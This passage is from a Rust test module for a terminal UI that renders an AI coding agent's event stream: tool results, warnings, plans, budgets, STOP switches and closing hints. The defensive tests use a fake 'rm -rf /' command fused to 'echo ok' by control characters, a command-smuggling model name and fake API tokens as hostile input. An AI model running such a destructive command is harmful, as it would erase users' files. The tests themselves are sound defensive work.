            plain(&apply(&stray.to_string(), &mut live, 200)),
            "● bash ls"
        );
    }

    /// The `agent` tool's round report is a count, not raw JSON, and keeps nothing to open.
    #[test]
    fn tool_result_agent_round_report_is_a_count() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let mut result = |doc: Value, err: bool| run_tool(&mut live, "agent", doc, err, 200);
        let one = serde_json::json!({"proposed":[],"refused":[],"round_id":"call_1",
            "spawned":[{"agent_id":"call_1#0","status":"running"}]});
        assert_eq!(plain(&result(one, false)), "  ⎿  1 helper started");
        let mixed = serde_json::json!({"round_id":"r","spawned":[{},{}],"refused":[{"why":"x"}],
            "proposed":[{},{},{}]});
        let row = result(mixed, true);
        assert_eq!(
            plain(&row),
            "  ⎿  2 helpers started, 1 refused, 3 proposed, not started"
        );
        assert_eq!(row[0][0].style.fg, Some(Color::Red));
        let none = serde_json::json!({"spawned":[],"refused":[{},{}],"proposed":[]});
        assert_eq!(
            plain(&result(none, false)),
            "  ⎿  0 helpers started, 2 refused"
        );
        // `spawned` that is not a list is not a round report.
        let other = serde_json::json!({"spawned":"yes"});
        assert_eq!(
            plain(&result(other.clone(), false)),
            format!("  ⎿  {other}")
        );
        assert!(live.last_output.is_none());
    }

    /// One-row fields keep their first line only, and odd numbers are not drawn.
    #[test]
    fn one_row_fields_drop_later_lines_and_insane_numbers() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let two = "one\ntwo";
        let mut row = |event: Value| plain(&line(&event.to_string(), &mut live));
        let rows = [
            row(serde_json::json!({"type":"process_start","model":two,"version":"v","cwd":"c"})),
            row(serde_json::json!({"type":"spawn_decision","downgraded_to":two,"reason":two})),
            row(
                serde_json::json!({"type":"subagent_start","call_id":"c","subagent_type":two,"model":two}),
            ),
            row(
                serde_json::json!({"type":"subagent_end","call_id":"c","status":two,"duration_secs":-1.0,"cost_usd":-0.5}),
            ),
            row(
                serde_json::json!({"type":"subagent_end","call_id":"c","status":"ok","duration_secs":1e300,"cost_usd":1e300}),
            ),
            row(
                serde_json::json!({"type":"subagent_end","call_id":"c","status":"ok","duration_secs":999999.0,"cost_usd":0.0}),
            ),
            row(serde_json::json!({"type":"model_switch","from":two,"to":"next\nline"})),
            row(serde_json::json!({"type":"skill_loaded","name":two})),
            row(serde_json::json!({"type":two})),
        ];
        assert_eq!(
            rows,
            [
                "❯ chela v · one · c",
                "  agent request → one: one",
                "  ▸ agent one started · one",
                "  ◂ agent one one",
                "  ◂ agent agent ok",
                "  ◂ agent agent ok · 999999s · $0.00",
                "  model one → next",
                "● skill one",
                "[one]",
            ]
        );
        assert_eq!(live.model, "next");
        // An empty `to` names no model: the one in use stays.
        line(
            r#"{"type":"model_switch","from":"next","to":""}"#,
            &mut live,
        );
        assert_eq!(live.model, "next");
        let hint = closing_hint(Some(2), "", &live.model, (false, false)).unwrap();
        assert!(
            !hint.contains('\n') && hint.contains("--model next "),
            "{hint}"
        );
    }

    /// #456 V14: the kept output is capped, and says how much it left out.
    #[test]
    fn tool_result_kept_output_is_capped_and_scrubbed() {
        let _guard = display_test_lock();
        let ghp = format!("ghp_{}", "A".repeat(36));
        let mut body: Vec<String> = (0..500).map(|i| format!("line {i}")).collect();
        body[1] = ghp.clone();
        let mut live = Live::default();
        apply(
            &serde_json::json!({"type":"tool_result","id":"1","output":body.join("\n")})
                .to_string(),
            &mut live,
            200,
        );
        let kept = live.last_output.expect("kept");
        assert_eq!(kept.len(), 201);
        assert_eq!(plain(&kept[200..]), "    … 300 more lines not shown");
        assert!(plain(&kept[1..2]).contains("[REDACTED:") && !plain(&kept).contains(&ghp));
    }

    /// #457 V17: exit codes 2, 3 and 4 and an auth error have a next step; others do not.
    #[test]
    fn closing_hint_names_the_next_step_for_known_exits() {
        let hint = |exit, code, model| closing_hint(exit, code, model, (false, false));
        let policy = "denied by policy. Start again with: chela-tui";
        for model in ["prov/m-1", "a.b_c:d/e@f+g-1", "X"] {
            assert_eq!(
                hint(Some(2), "", model).unwrap(),
                format!("{policy} --model {model} --sandbox workspace-write")
            );
        }
        // Not a plain token (empty, an option, a space, a masked or quoted value): no --model.
        for model in [
            "",
            "-x",
            "--policy",
            "a b",
            "[REDACTED:github-token]",
            "m;rm",
            "m'",
            "ม",
        ] {
            assert_eq!(
                hint(Some(2), "provider_auth", model).unwrap(),
                format!("{policy} --sandbox workspace-write"),
                "{model:?}"
            );
        }
        // The session already had --sandbox: no command that would be denied again.
        let boxed = closing_hint(Some(2), "", "m", (true, false)).unwrap();
        assert!(
            boxed.starts_with("denied by policy") && boxed.contains("/help"),
            "{boxed}"
        );
        assert!(
            !boxed.contains("chela-tui") && !boxed.contains("workspace-write"),
            "{boxed}"
        );
        assert_eq!(
            hint(Some(4), "", "m").unwrap(),
            "context is full. Start a new session, and use /compact earlier next time"
        );
        assert_eq!(
            closing_hint(Some(4), "", "m", (true, false)),
            hint(Some(4), "", "m")
        );
        // Nothing here promises a resume of the closed session.
        for exit in [2, 3, 4] {
            let text = hint(Some(exit), "", "m").unwrap();
            assert!(
                !text.contains("--continue") && !text.contains("saved"),
                "{text}"
            );
        }
        for (exit, code) in [
            (Some(3), ""),
            (Some(3), "provider_auth"),
            (None, "provider_auth"),
        ] {
            assert!(hint(exit, code, "m").unwrap().contains("chela doctor"));
        }
        // An auth error that was recovered is not why a session ended with another code.
        for (exit, code) in [
            (Some(0), ""),
            (Some(0), "provider_auth"),
            (Some(1), "provider_auth"),
            (Some(1), "turn_failed"),
            (None, ""),
        ] {
            assert_eq!(hint(exit, code, "m"), None, "{exit:?} {code}");
        }
        // The two inputs come from `process_end` and the last `error`.
        let mut live = Live::default();
        line(
            r#"{"type":"error","code":"provider_auth","message":"m"}"#,
            &mut live,
        );
        line(r#"{"type":"process_end","exit_code":3}"#, &mut live);
        assert_eq!(
            (live.exit_code, live.last_error_code.as_str()),
            (Some(3), "provider_auth")
        );
    }

    #[test]
    fn non_json_line_is_shown_rather_than_dropped() {
        let mut live = Live::default();
        let out = line("not json at all", &mut live);
        assert!(plain(&out).contains("not json at all"));
    }

    /// chela#1000 (T-W1): an `error` event with `fatal:false` is a warning — yellow with
    /// a warning glyph, never the red failure cross — and it changes no turn state.
    /// `fatal:true` and a missing `fatal` keep the failure rendering.
    #[test]
    fn non_fatal_error_event_renders_as_a_warning_not_a_failure() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        line(r#"{"type":"turn_start","turn":3}"#, &mut live);
        let (busy, turn, tool) = (live.busy, live.turn, live.tool.clone());

        let warning = line(
            r#"{"type":"error","code":"provider_warning","message":"slow down","fatal":false}"#,
            &mut live,
        );
        let text = plain(&warning);
        assert!(text.starts_with("⚠ provider_warning · slow down"), "{text}");
        assert!(!text.contains('✗'), "{text}");
        assert_eq!(warning[0][0].style.fg, Some(Color::Yellow));
        assert_eq!(
            (live.busy, live.turn, live.tool.clone()),
            (busy, turn, tool),
            "a warning must not change turn state"
        );

        for fatal in [
            r#"{"type":"error","code":"provider_warning","message":"boom","fatal":true}"#,
            r#"{"type":"error","code":"E1","message":"boom"}"#,
            r#"{"type":"error","code":"E1","message":"boom","fatal":"false"}"#,
        ] {
            let failure = line(fatal, &mut live);
            assert!(plain(&failure).starts_with("✗ "), "{fatal}");
            assert_eq!(failure[0][0].style.fg, Some(Color::Red), "{fatal}");
        }

        set_ascii(true);
        let ascii = line(
            r#"{"type":"error","code":"provider_warning","message":"slow down","fatal":false}"#,
            &mut live,
        );
        set_ascii(false);
        assert!(
            plain(&ascii).starts_with("! provider_warning"),
            "{}",
            plain(&ascii)
        );
    }

    #[test]
    fn no_color_env_drops_fg_but_keeps_bold_and_dim_distinguishable() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        set_no_color(true);
        let out = line(
            r#"{"type":"error","code":"E1","message":"boom"}"#,
            &mut live,
        );
        assert_eq!(out[0][0].style.fg, None);
        set_no_color(false);
    }

    #[test]
    fn ascii_mode_uses_fallback_glyphs() {
        let _guard = display_test_lock();
        set_ascii(true);
        let mut live = Live::default();
        let out = line(r#"{"type":"turn_end","stop_reason":"done"}"#, &mut live);
        assert!(plain(&out).starts_with("OK"));
        set_ascii(false);
    }

    /// #975: VT, FF and NEL are line breaks too, so like `\r` none of them may fuse
    /// two lines; format chars pass through for the display forms to escape.
    #[test]
    fn sanitize_turns_vt_ff_and_nel_into_line_breaks_and_keeps_format_chars() {
        for brk in ["\u{B}", "\u{C}", "\u{85}", "\u{2028}", "\u{2029}"] {
            assert_eq!(
                sanitize(format!("echo ok{brk}rm -rf /")),
                "echo ok\nrm -rf /",
                "{brk:?} must not fuse two lines"
            );
        }
        // Cf is kept here (#975): the display forms escape it, not the wire text.
        assert_eq!(
            sanitize("a\u{202E}b\u{200D}c".into()),
            "a\u{202E}b\u{200D}c"
        );
    }

    /// #820 R1 addendum: a lone `\r` must never be silently dropped -- that fused
    /// "echo ok\rrm -rf /" into "echo okrm -rf /" with no line break shown at all,
    /// so the card's `action_rows` could never give the second command its own row.
    #[test]
    fn sanitize_collapses_a_lone_carriage_return_to_a_newline_rather_than_dropping_it() {
        assert_eq!(
            sanitize("echo ok\rrm -rf /".to_string()),
            "echo ok\nrm -rf /"
        );
        // \r\n still collapses to a single \n, not two.
        assert_eq!(
            sanitize("echo ok\r\nrm -rf /".to_string()),
            "echo ok\nrm -rf /"
        );
    }

    /// chela#844 W3-2 round 2 (I2) + chela#849 round 5 (C1), carried from
    /// main: manual /compact outcomes render, with `reason` for any code.
    #[test]
    fn compact_notice_renders_a_rule_line_with_its_reason() {
        let mut live = Live::default();
        for (json, want) in [
            (
                r#"{"type":"compact_notice","code":"compact_noop"}"#,
                "nothing to compact yet",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_interrupted"}"#,
                "interrupted",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_blocked","reason":"not ready: handoff stale"}"#,
                "not ready: handoff stale",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_blocked"}"#,
                "blocked",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_hook_failed","reason":"hook timed out"}"#,
                "hook timed out",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_hook_failed"}"#,
                "hook failed",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_veto_overridden","reason":"state stale"}"#,
                "gate said no — proceeded (fail-open) — state stale",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_veto_overridden"}"#,
                "gate said no — proceeded (fail-open)",
            ),
            (
                r#"{"type":"compact_notice","code":"post_compact_context_added","reason":"5 bytes"}"#,
                "resume context added — 5 bytes",
            ),
            (
                r#"{"type":"compact_notice","code":"post_compact_hook_failed","reason":"hook timed out"}"#,
                "PostCompact hook failed — hook timed out",
            ),
            (
                r#"{"type":"compact_notice","code":"compact_transcript_unavailable","reason":"disk full"}"#,
                "no transcript for the hooks (transcript_path empty) — disk full",
            ),
        ] {
            let out = line(json, &mut live);
            assert_eq!(out.len(), 1, "the notice must be exactly one row: {json}");
            let text = plain(&out);
            assert!(text.contains("/compact"), "notice line missing: {text}");
            assert!(text.contains(want), "{want:?} missing: {text}");
            // chela#864 AC3: a named arm, never the raw-code fallthrough.
            assert!(!text.contains("compact_veto_overridden"), "{text}");
            assert!(!text.contains("post_compact_context_added"), "{text}");
            assert!(!text.contains("post_compact_hook_failed"), "{text}");
            assert!(!text.contains("compact_transcript_unavailable"), "{text}");
        }
    }

    /// chela#849 round 5 (I3), carried from main: a real `Event::CompactNotice`
    /// through the real `StreamEmitter`, decoded by this crate's `apply()`.
    /// unix-only: chela-transport does not compile on Windows.
    #[test]
    #[cfg(unix)]
    fn compact_hook_failed_round_trips_through_the_real_wire_format() {
        assert_round_trip(
            "compact_hook_failed",
            "hook timed out",
            "hook failed (fail-open)",
        );
    }

    /// chela#864 AC4: both new codes survive the real wire format.
    #[test]
    #[cfg(unix)]
    fn compact_veto_overridden_round_trips_through_the_real_wire_format() {
        assert_round_trip(
            "compact_veto_overridden",
            "state stale",
            "gate said no — proceeded (fail-open)",
        );
    }

    #[test]
    #[cfg(unix)]
    fn post_compact_context_added_round_trips_through_the_real_wire_format() {
        assert_round_trip(
            "post_compact_context_added",
            "5 bytes",
            "resume context added",
        );
    }

    /// chela#281 PR-281b (T10): a real `Event::CommandReply` through the real `StreamEmitter`,
    /// decoded by this crate's `apply()`: one dim row per line, none dropped.
    #[test]
    #[cfg(unix)]
    fn command_reply_round_trips_through_the_real_wire_format() {
        use std::io::Write;
        use std::sync::{Arc, Mutex};

        #[derive(Clone, Default)]
        struct Recorder(Arc<Mutex<Vec<u8>>>);
        impl Write for Recorder {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                self.0.lock().expect("lock").extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }

        let recorder = Recorder::default();
        let emitter = chela_transport::StreamEmitter::new(Box::new(recorder.clone()), "test-agent");
        emitter
            .emit(&chela_transport::Event::CommandReply {
                command: "tasks".to_string(),
                lines: vec!["[tasks] one".to_string(), "[tasks] two".to_string()],
                code: None,
            })
            .expect("emit");
        let wire = String::from_utf8(recorder.0.lock().expect("lock").clone()).expect("utf8");
        let mut live = Live::default();
        let out = line(wire.lines().next().expect("a line"), &mut live);
        assert_eq!(out.len(), 2, "one row per reply line");
        let text = plain(&out);
        assert!(
            text.contains("[tasks] one") && text.contains("[tasks] two"),
            "{text}"
        );
    }

    /// A reply line is scrubbed and sanitised here too: a producer that skipped its own
    /// redaction (older version, replayed log) cannot put a credential or an escape on screen.
    #[test]
    fn command_reply_lines_are_scrubbed_and_sanitised_by_the_consumer() {
        let mut live = Live::default();
        let key = "sk-ant-0123456789abcdefghijklmnopqrstuvwxyz";
        let frame = serde_json::json!({
            "type": "command_reply",
            "command": "tasks",
            "lines": [format!("key {key}"), "red\u{1b}[31m text"],
        })
        .to_string();
        let text = plain(&line(&frame, &mut live));
        assert!(!text.contains(key), "{text}");
        assert!(!text.contains('\u{1b}'), "{text}");
        assert!(text.contains("key ") && text.contains("red"), "{text}");
    }

    /// A reply with no `lines` (or a hostile shape) renders nothing and never panics.
    #[test]
    fn command_reply_without_lines_renders_nothing() {
        let mut live = Live::default();
        assert!(line(r#"{"type":"command_reply","command":"tasks"}"#, &mut live).is_empty());
        assert!(
            line(
                r#"{"type":"command_reply","lines":[1,null,"ok"]}"#,
                &mut live
            )
            .len()
                <= 1
        );
    }

    /// #609: `event` as chela writes it (a real `StreamEmitter`), one wire line per event.
    #[cfg(unix)]
    fn wire(event: &chela_transport::Event) -> Vec<String> {
        use std::sync::{Arc, Mutex};

        #[derive(Clone, Default)]
        struct Recorder(Arc<Mutex<Vec<u8>>>);
        impl std::io::Write for Recorder {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                self.0.lock().expect("lock").extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let recorder = Recorder::default();
        let emitter = chela_transport::StreamEmitter::new(Box::new(recorder.clone()), "test-agent");
        emitter.emit(event).expect("emit");
        let bytes = recorder.0.lock().expect("lock").clone();
        let text = String::from_utf8(bytes).expect("utf8");
        text.lines().map(String::from).collect()
    }

    #[cfg(unix)]
    fn shown(event: &chela_transport::Event, live: &mut Live) -> String {
        let lines = wire(event);
        let rows: Vec<Logical> = lines.iter().flat_map(|l| line(l, live)).collect();
        plain(&rows)
    }

    /// #609: every event that was drawn as `[name]`, through the real wire format.
    #[test]
    #[cfg(unix)]
    fn kernel_events_are_drawn_as_rows() {
        use chela_transport::{BudgetLimits, Event};
        let _guard = display_test_lock();
        let limits = |max_wakes, max_usd| BudgetLimits {
            max_wakes,
            max_spawns: 4,
            max_forks: 2,
            max_usd,
            max_tokens: None,
        };
        let phase = |step, total, label: Option<&str>| Event::PhaseChange {
            from: None,
            to: "implement".into(),
            step,
            total,
            label: label.map(String::from),
        };
        let shell = |exit_code, output: &str, blocked: Option<&str>| Event::UserShellResult {
            id: "u1".into(),
            exit_code,
            output: output.into(),
            truncated: false,
            blocked: blocked.map(String::from),
        };
        let read = |content: Option<&str>, refused: Option<&str>| Event::ReadFileResult {
            id: "r1".into(),
            path: "src/a.rs".into(),
            content: content.map(String::from),
            size: content.map(|c| c.len() as u64),
            refused: refused.map(String::from),
            reason: refused.map(|_| "outside the work folder".into()),
        };
        let progress = |step: Option<&str>, status: &str| Event::PlanProgress {
            plan_id: "p1".into(),
            step_id: step.map(String::from),
            status: status.into(),
        };
        let stop = |hard, path: &str| Event::ProactiveStop {
            hard,
            path: path.into(),
        };
        let unsaved = |pending| Event::BudgetUnsaved {
            reason: "disk full".into(),
            pending,
        };
        for (event, want) in [
            (
                Event::PolicyOverride {
                    tool_name: "bash".into(),
                    original_policy_id: "headless".into(),
                    override_source: "config-signed".into(),
                    override_reason: "release job".into(),
                },
                "⚠ policy override bash · headless refused it, config-signed allowed it: release job",
            ),
            (
                Event::TurnRetry {
                    attempt: 2,
                    max: 5,
                    reason: "overloaded".into(),
                    backoff_secs: 4.0,
                },
                "▲ retrying attempt 2/5 in 4.0s · overloaded",
            ),
            (
                phase(Some(2), Some(6), Some("tests")),
                "◇ phase implement (step 2/6: tests)",
            ),
            (phase(Some(2), Some(6), None), "◇ phase implement (step 2/6)"),
            (phase(None, None, Some("tests")), "◇ phase implement (tests)"),
            (phase(None, None, None), "◇ phase implement"),
            (progress(Some("s2"), "started"), "◇ plan step s2 started"),
            (progress(None, "superseded"), "◇ plan ended superseded"),
            (
                Event::GoalDone {
                    diff_lines: Some(42),
                },
                "✓ goal done 42 lines changed",
            ),
            (
                Event::GoalDone { diff_lines: None },
                "✓ goal done size of the change unknown",
            ),
            (
                Event::GoalHeld {
                    reason: "goal is blocked".into(),
                },
                "▲ wakes held goal is blocked",
            ),
            (stop(false, "/h/STOP"), "■ STOP /h/STOP · wakes held; remove the file to end the STOP"),
            (
                stop(true, "/h/STOP"),
                "■ hard STOP /h/STOP · wakes held, running agents cancelled; remove or change it first, then /proactive resume",
            ),
            (
                stop(true, ""),
                "■ hard STOP still in force: wakes held; /proactive resume releases it",
            ),
            (
                Event::BudgetExhausted {
                    reason: "max wakes 10".into(),
                },
                "■ budget exhausted no new wakes or agents this session · max wakes 10",
            ),
            (
                Event::BudgetRaised {
                    from: limits(5, Some(2.5)),
                    to: limits(10, None),
                },
                "▲ budget raised wakes 5 → 10, usd 2.5 → no limit",
            ),
            (
                unsaved(true),
                "▲ budget not saved a resume may undercount the spend · disk full",
            ),
            (
                unsaved(false),
                "▲ budget not saved spend written again since · disk full",
            ),
            (
                shell(Some(0), "one\ntwo", None),
                "  ⎿  shell · one  (+1 lines · ctrl+o)",
            ),
            (shell(Some(3), "no", None), "  ⎿  shell · no · exit code 3"),
            (
                shell(None, "not allowed", Some("headless")),
                "  ⎿  shell · blocked by headless: not allowed",
            ),
            (
                read(Some("fn a() {}\n}\n"), None),
                "  ⎿  read src/a.rs · fn a() {}  (+1 lines · ctrl+o)",
            ),
            (
                read(None, Some("workspace")),
                "  ⎿  read src/a.rs · refused by workspace: outside the work folder",
            ),
        ] {
            assert_eq!(shown(&event, &mut Live::default()), want, "{event:?}");
        }
    }

    /// #609: a plan is drawn once per change, however many events chela sends for it.
    #[test]
    #[cfg(unix)]
    fn a_plan_is_drawn_once_per_change() {
        use chela_transport::plan_snapshot::{PlanStepWire, StepStatus};
        use chela_transport::Event;
        let _guard = display_test_lock();
        let mut live = Live::default();
        let plan = |status| Event::Plan {
            schema: 1,
            revision: 1,
            task: Some(1),
            turn: 1,
            steps: [("s1", "read", StepStatus::Done), ("s2", "write", status)]
                .map(|(id, title, status)| PlanStepWire {
                    id: id.into(),
                    title: title.into(),
                    status,
                })
                .into(),
            truncated: false,
            replay: false,
        };
        let started = plan(StepStatus::InProgress);
        assert_eq!(shown(&started, &mut live), "◇ plan 1/2 done · now: write");
        let step = Event::PlanStepStatus {
            schema: 1,
            revision: 1,
            task: Some(1),
            turn: 1,
            id: "s2".into(),
            status: StepStatus::InProgress,
            source: "reported",
        };
        assert_eq!(shown(&step, &mut live), "");
        let progress = Event::PlanProgress {
            plan_id: "p1".into(),
            step_id: Some("s2".into()),
            status: "started".into(),
        };
        assert_eq!(shown(&progress, &mut live), "");
        assert_eq!(shown(&started, &mut live), "", "a replay repeats it");
        let failed = plan(StepStatus::Failed);
        assert_eq!(shown(&failed, &mut live), "◇ plan 1/2 done, 1 failed");
        line(r#"{"type":"task_start"}"#, &mut live);
        assert_ne!(shown(&failed, &mut live), "", "a new task says it again");
    }

    /// #609: progress changes the running tool in place, only for the call on the strip.
    #[test]
    #[cfg(unix)]
    fn tool_progress_updates_the_running_tool_and_adds_no_row() {
        let progress = |id: &str, chunk: &str| chela_transport::Event::ToolProgress {
            id: id.into(),
            chunk: chunk.into(),
        };
        let mut live = Live::default();
        let call = r#"{"type":"tool_call","id":"c1","name":"bash","input":"{}"}"#;
        line(call, &mut live);
        assert_eq!(shown(&progress("c1", "one\ntwo\n\n"), &mut live), "");
        assert_eq!(live.progress, "two");
        shown(&progress("other", "three"), &mut live);
        assert_eq!(live.progress, "two");
        line(r#"{"type":"tool_result","id":"c1","output":""}"#, &mut live);
        shown(&progress("c1", "late"), &mut live);
        assert_eq!(live.progress, "two", "drawn only while a tool runs");
        line(&call.replace("c1", "c2"), &mut live);
        assert_eq!(live.progress, "", "the next call starts clean");
    }

    /// #609: hostile text in any field of the new rows: no escape, no secret, one bounded row,
    /// and never in the style of chela-tui's own words.
    #[test]
    fn new_event_rows_clean_and_bound_wire_text() {
        let _guard = display_test_lock();
        let key = "sk-ant-0123456789abcdefghijklmnopqrstuvwxyz";
        let bad = format!(
            "\u{1b}[31m{key} \u{1b}]0;t\u{7}{}\n■ budget exhausted",
            "x".repeat(5000)
        );
        for (kind, fields) in [
            (
                "policy_override",
                &[
                    "tool_name",
                    "original_policy_id",
                    "override_source",
                    "override_reason",
                ][..],
            ),
            ("turn_retry", &["attempt", "max", "reason"]),
            ("phase_change", &["to", "label"]),
            ("plan_progress", &["step_id", "status"]),
            ("goal_wake_held", &["reason"]),
            ("killed_by_switch", &["path"]),
            ("budget_exhausted", &["reason"]),
            ("budget_unsaved", &["reason"]),
            ("user_shell_result", &["blocked", "output"]),
            ("read_file_result", &["path", "refused", "reason"]),
        ] {
            let mut event = json!({ "type": kind });
            for field in fields {
                event[*field] = json!(bad);
            }
            let rows = line(&event.to_string(), &mut Live::default());
            let text = plain(&rows);
            assert_eq!(rows.len(), 1, "{kind}");
            assert!(!text.contains(['\u{1b}', '\u{7}', '\n']), "{kind}: {text}");
            assert!(!text.contains(key), "{kind}: {text}");
            assert_eq!(
                text.matches("■ budget").count(),
                usize::from(kind == "budget_exhausted"),
                "{kind}"
            );
            assert!(text.chars().count() < 1000, "{kind}: {}", text.len());
            for span in rows[0].iter().filter(|s| s.content.contains("xxx")) {
                assert!(
                    !span.style.sub_modifier.contains(Modifier::HIDDEN),
                    "{kind}"
                );
            }
        }
        let steps = json!([{"id":"s1","title":bad,"status":"in_progress"}]);
        let limits = json!({ "max_wakes": bad });
        let raised = json!({"type":"budget_raised","from":limits,"to":{"max_wakes":2}});
        for event in [json!({"type":"plan","steps":steps}), raised] {
            let text = plain(&line(&event.to_string(), &mut Live::default()));
            assert!(
                !text.contains(['\u{1b}', '\n']) && !text.contains(key),
                "{text}"
            );
            assert!(text.chars().count() < 300, "{text}");
        }
        let mut live = Live::default();
        line(r#"{"type":"tool_call","id":"c","name":"bash"}"#, &mut live);
        let chunk = bad.replace("\n■ budget exhausted", "");
        let event = json!({"type":"tool_progress","id":"c","chunk":chunk});
        assert!(line(&event.to_string(), &mut live).is_empty());
        let text = &live.progress;
        assert!(text.contains("xxx") && text.chars().count() < 300, "{text}");
        assert!(!text.contains('\u{1b}') && !text.contains(key), "{text}");
    }

    /// #609 review: the text of the rows for one JSON event on a fresh session.
    fn row_text(event: &Value) -> String {
        plain(&line(&event.to_string(), &mut Live::default()))
    }

    /// #609 review: with two steps in progress the snapshot line does not change when the
    /// second starts, so the step's own row says it; a failed step always has its own row.
    #[test]
    fn a_plan_step_change_is_never_left_out() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let mut send = |second: &str, status: &str| {
            let steps = json!([{"id":"s1","title":"read","status":"in_progress"},
                {"id":"s2","title":"write","status":second}]);
            [
                json!({"type":"plan","steps":steps}),
                json!({"type":"plan_step_status","id":"s2","status":second}),
                json!({"type":"plan_progress","plan_id":"p","step_id":"s2","status":status}),
            ]
            .map(|e| plain(&line(&e.to_string(), &mut live)))
        };
        let first = "◇ plan 0/2 done · now: read";
        assert_eq!(send("pending", "retry_requested"), [first, "", ""]);
        let started = "◇ plan step s2 started";
        assert_eq!(send("in_progress", "started"), ["", "", started]);
        let failed = "◇ plan 0/2 done, 1 failed · now: read";
        let step = "◇ plan step s2 failed";
        assert_eq!(send("failed", "failed"), [failed, "", step]);
    }

    /// #609 review: a cleared plan is said once, and the same plan is drawn again after it.
    #[test]
    fn a_cleared_plan_is_said() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let mut send = |steps: Value| {
            let event = json!({"type":"plan","steps":steps}).to_string();
            plain(&line(&event, &mut live))
        };
        let steps = json!([{"id":"s1","title":"read","status":"in_progress"}]);
        let row = "◇ plan 0/1 done · now: read";
        assert_eq!(send(json!([])), "");
        assert_eq!(send(steps.clone()), row);
        assert_eq!(send(json!([])), "◇ plan cleared");
        assert_eq!(send(json!([])), "");
        assert_eq!(send(steps), row);
    }

    /// #609 review: a turn nobody typed says what started it; a typed one draws nothing.
    #[test]
    #[cfg(unix)]
    fn a_turn_started_by_a_wake_says_so() {
        let _guard = display_test_lock();
        let task = |wake: Option<&str>| chela_transport::Event::TaskStart {
            task_number: 2,
            model: None,
            prompt: None,
            prompt_truncated: false,
            wake_source: wake.map(String::from),
        };
        let mut live = Live::default();
        assert_eq!(shown(&task(None), &mut live), "");
        assert_eq!(
            shown(&task(Some("timer+background_done")), &mut live),
            "◇ started by a wake timer + background done"
        );
    }

    /// #609 review: a null exit code is a command that was killed, ran out of time or never ran.
    #[test]
    fn a_shell_result_without_an_exit_code_says_so() {
        let _guard = display_test_lock();
        let event = |out: &str| json!({"type":"user_shell_result","exit_code":null,"output":out});
        let none = "no exit code (killed, timed out, did not run or unknown)";
        for (out, first) in [("part", "part"), ("", "(no output)")] {
            let want = format!("  ⎿  shell · {first} · {none}");
            assert_eq!(row_text(&event(out)), want);
        }
    }

    /// #609 review: an answer with nothing to show says so, and blank first lines are skipped.
    #[test]
    fn an_empty_answer_is_not_a_dangling_row() {
        let _guard = display_test_lock();
        let shell = |out: &str| json!({"type":"user_shell_result","exit_code":0,"output":out});
        let read = |text: &str| json!({"type":"read_file_result","path":"a","content":text});
        for (event, want) in [
            (shell(""), "shell · (no output)"),
            (read(""), "read a · (empty)"),
            (read("\n\n"), "read a · (blank)  (+1 lines · ctrl+o)"),
            (shell("\n\nhi"), "shell · hi  (+2 lines · ctrl+o)"),
        ] {
            assert_eq!(row_text(&event), format!("  ⎿  {want}"));
        }
    }

    /// #609 review: a refusal is one because the field is there, whatever it holds; its reason
    /// is the first line with text, and `…` says that there is more.
    #[test]
    fn a_refusal_is_never_drawn_as_a_result() {
        let _guard = display_test_lock();
        for (event, want) in [
            (
                json!({"type":"user_shell_result","exit_code":null,"blocked":"","output":"no"}),
                "shell · blocked: no",
            ),
            (
                json!({"type":"user_shell_result","blocked":"r1","output":"\n\nwhy\nmore\n"}),
                "shell · blocked by r1: why…",
            ),
            (
                json!({"type":"read_file_result","path":"a","refused":"","reason":"no\n"}),
                "read a · refused: no",
            ),
        ] {
            assert_eq!(row_text(&event), format!("  ⎿  {want}"));
        }
        let stop = |hard: Value| json!({"type":"killed_by_switch","hard":hard,"path":"/s"});
        for hard in [json!(true), json!(null), json!("yes")] {
            let text = row_text(&stop(hard));
            assert!(text.starts_with("■ hard STOP /s"), "{text}");
        }
        assert_eq!(
            row_text(&stop(json!(false))),
            "■ STOP /s · wakes held; remove the file to end the STOP"
        );
        let bare = row_text(&json!({"type":"killed_by_switch","path":"/s"}));
        assert!(bare.starts_with("■ hard STOP"), "{bare}");
        let soft = row_text(&json!({"type":"killed_by_switch","hard":false,"path":"/s"}));
        assert!(soft.starts_with("■ STOP /s"), "{soft}");
        assert!(!soft.contains("/proactive resume"), "{soft}");
        assert!(soft.contains("remove"), "{soft}");
        let hard = row_text(&json!({"type":"killed_by_switch","hard":true,"path":"/s"}));
        assert!(
            hard.contains("remove") && hard.contains("/proactive resume"),
            "{hard}"
        );
    }

    /// #609 review: progress is read, never answered, so it takes the transcript's form: every
    /// script stays readable, and what could reorder or hide text is still escaped.
    #[test]
    fn tool_progress_keeps_every_script_and_escapes_bidi() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        line(r#"{"type":"tool_call","id":"c","name":"bash"}"#, &mut live);
        let mut send = |chunk: &str| {
            let event = json!({"type":"tool_progress","id":"c","chunk":chunk});
            line(&event.to_string(), &mut live);
            live.progress.clone()
        };
        let text = "✓ café │ 日本語 น้ำ";
        assert_eq!(send(text), text);
        let bad = "a\u{202E}b\u{200B}c\u{1b}[31md\u{7}\u{85}ok\u{2066}";
        assert_eq!(send(bad), "ok⟨U+2066⟩");
        let one = send(&bad.replace('\u{85}', " "));
        assert!(one.starts_with("a⟨U+202E⟩b⟨U+200B⟩c"), "{one}");
        assert!(!one.contains(['\u{1b}', '\u{7}']), "{one}");
        assert!(send(&"é".repeat(5000)).chars().count() <= 201);
    }

    /// #609: every event chela can send is drawn, or is on this list. The names come from
    /// `Event::type_name`, whose match the compiler keeps complete, so a new event fails here
    /// until someone decides how it is shown.
    #[test]
